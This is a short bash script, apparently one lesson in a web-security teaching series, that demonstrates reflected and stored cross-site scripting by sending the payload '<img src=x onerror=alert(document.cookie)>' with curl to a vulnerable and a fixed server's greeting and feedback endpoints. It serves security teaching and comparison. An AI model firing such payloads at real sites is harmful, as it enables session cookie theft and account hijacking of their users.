#!/bin/bash
# 05｜XSS：Reflected（網址帶進來）與 Stored（存進資料庫，每個人看都中）
. "$(dirname "$0")/lib.sh"
P='<img src=x onerror=alert(document.cookie)>'
run "curl -s -G $V/greet --data-urlencode \"name=$P\""
run "curl -s -G $F/greet --data-urlencode \"name=$P\""
run "curl -s -X POST $V/feedback --data-urlencode \"msg=$P\" >/dev/null; curl -s $V/feedback | grep -o '<li>.*</li>' | head -2"
run "curl -s -G $F/greet --data-urlencode 'name=Alice'"
